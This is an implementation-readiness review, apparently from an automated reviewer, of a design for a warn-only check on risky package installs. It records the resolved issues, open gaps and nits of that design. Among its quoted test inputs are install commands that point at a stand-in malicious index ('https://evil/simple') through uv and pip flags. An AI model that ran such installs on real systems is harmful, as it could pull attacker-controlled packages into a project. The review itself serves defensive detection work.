---
review: readiness
reviewer: egm-implementation-readiness
doc: docs/designs/2026-12-03-risky-install-check.md
doc_sha256: 9aeb9b7cc6a3fc4e7f82396ffb3b701ec91730da944f1ccd8e866fb36ac25417
reviewer_run: a2d010942233645b8
verdict: GO
blockers: 0
---

# Implementation-readiness review (Goldfish, final text)

Read: persona, standard, the final doc, the round-1 adversarial report, `scripts/risky-install-check.js`, `tests/risky-install-check.test.js`, `scripts/gates-engine.js` lines 6410-6430. No commands run.

**Buildable:** yes. Exact files, functions and exports, regex rules per kind, the one-line wiring (inside the try/catch that only adds advisories, so it cannot deny), packaging ceilings and named tests. No open design choices.

**Round-1 Majors checked against the code:** 1 short flags, resolved and tested. 2 unbounded repeats, resolved in practice (remaining `\s+` are each followed by a fixed token, so linear; the round-1 string is in the timing test). 3 sudo forms, resolved and tested. 4 verb gaps, resolved in code (some runners lacked tests). 5 other registry routes, only partly resolved (below). 6 proxies, resolved and tested quiet. 7 evasion section, resolved.

## Major

- custom-registry misses (a) the upper-case `NPM_CONFIG_REGISTRY=...` form, because the pattern had no `i` flag, and (b) uv's named index `uv add --index name=https://evil/simple pkg`. Not blocking (opt-in, warn-only). **Resolved in code after this review, no doc change** (the doc's rule already covers inline registry variables and `--index` with a non-default URL): the pattern is now case-insensitive and allows an optional `name=` before the URL; tests added for both, plus `pnpm dlx`, `bunx`, `pipx run --spec`, `npm in`.

## Nits

- `npx lighthouse https://example.com` warns as from-url (a runner with a URL argument). **Accepted:** opt-in, warn-only; listed here.
- system-wide leaves out `bun`. **Accepted:** `bun` installs are per-project by default; noted.
- "every repeat is bounded" is not literal. **Accepted:** the precise claim is no nested or overlapping unbounded repeats; the timing tests back it.
- Hook test's not-opted-in case inherited `process.env`. **Resolved:** the test deletes `THUMBGATE_RISKY_INSTALLS` from its env.
- `pip install -ihttps://evil/simple x` warns under from-url instead of custom-registry. **Accepted:** still warns.
- Two hostile samples are 15 and 18 KB, not 20-50 KB. **Accepted.**
- `YARN_NPM_REGISTRY_SERVER` not covered. **Accepted:** another exported-variable gap of the kind the Known gaps section lists.

Verdict: GO
